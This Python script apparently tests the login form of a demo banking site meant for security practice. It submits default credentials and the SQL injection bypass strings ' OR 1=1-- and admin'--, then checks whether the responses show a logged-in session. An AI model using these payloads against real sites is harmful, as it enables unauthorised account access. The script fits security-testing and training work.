import re
import sys
import urllib.error
import urllib.parse
import urllib.request

sys.stdout.reconfigure(encoding="utf-8")
T = "http://demo.testfire.net"
HDR = {"User-Agent": "Mozilla/5.0 (Windows NT 10.0; Win64; x64) Chrome/131.0.0.0",
       "Content-Type": "application/x-www-form-urlencoded"}


def probe(uid, pw):
    r = urllib.request.Request(T + "/doLogin",
                               data=urllib.parse.urlencode(
                                   {"uid": uid, "passw": pw, "btnSubmit": "Login"}).encode(),
                               headers=HDR, method="POST")
    try:
        with urllib.request.urlopen(r, timeout=25) as resp:
            st, url, body = resp.status, resp.geturl(), resp.read().decode("utf-8", "replace")
            hdrs = dict(resp.headers)
    except urllib.error.HTTPError as e:
        st, url = e.code, e.headers.get("location", "")
        body, hdrs = e.read().decode("utf-8", "replace"), dict(e.headers)
    return st, url, hdrs, body


for uid, pw in (("admin", "admin"), ("jdoe", "wrongpass"), ("' OR 1=1--", "x"),
                ("admin'--", "x")):
    st, url, h, b = probe(uid, pw)
    title = re.search(r"<title[^>]*>(.*?)</title>", b, re.S | re.I)
    print(f"\n=== uid={uid!r} pw={pw!r}")
    print(f"  status={st} final_url={url}")
    print(f"  location={h.get('Location')!r}")
    print(f"  title={(title.group(1).strip()[:70] if title else 'NONE')!r}")
    print(f"  bodylen={len(b)}  has_pw_field={'type=\"password\"' in b.lower()}")
    print(f"  markers: Sign Off={'Sign Off' in b} Welcome={'Welcome' in b} "
          f"logout={'logout.jsp' in b} main={'main.jsp' in b} "
          f"acct={'ACCOUNT' in b.upper()}")
